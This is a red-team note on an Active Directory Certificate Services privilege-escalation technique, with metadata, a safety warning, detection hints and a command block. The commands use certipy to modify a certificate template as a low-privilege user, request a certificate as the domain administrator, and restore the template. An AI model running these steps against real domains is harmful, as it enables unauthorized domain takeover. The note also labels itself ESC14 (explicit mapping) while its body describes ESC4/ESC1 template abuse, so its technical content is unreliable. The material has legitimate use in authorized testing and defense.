---
note_id: AD-4C-02
title: "AD CS ESC14 (explicit certificate mapping)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: true
tools: [certipy, certify]
canvas_node_id: 4f8376c14750
tags: [active-directory, technique, phase/privesc, mitre/T1649, state-modifying]
---

# AD CS ESC14 (explicit certificate mapping)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Audit altSecurityIdentities changes and correlate explicit mappings with certificate-based authentication.

---

### Affected object / attribute
**Template ACEs** — `WriteProperty` on `msPKI-Certificate-Name-Flag`.

### Concept (deep)
Weak ACE patterns let an attacker **flip SAN supply** → chain into ESC1. Same **modify → exploit → restore** discipline.

### Commands
```bash
# ── Inspect template ACLs ────────────────────────────────────────────
Get-DomainObjectAcl -Identity "CN=VulnTemplate,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local" -ResolveGUIDs

# ── Modify, exploit, restore (as ESC4) ───────────────────────────────
certipy template -u lowpriv@corp.local -p 'Password123!' \
  -template VulnTemplate -save-old
certipy req ... -template VulnTemplate -upn administrator@corp.local
certipy template -u lowpriv@corp.local -p 'Password123!' \
  -template VulnTemplate -restore
```

### Detection
**5136** on templates; baseline template ACLs.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
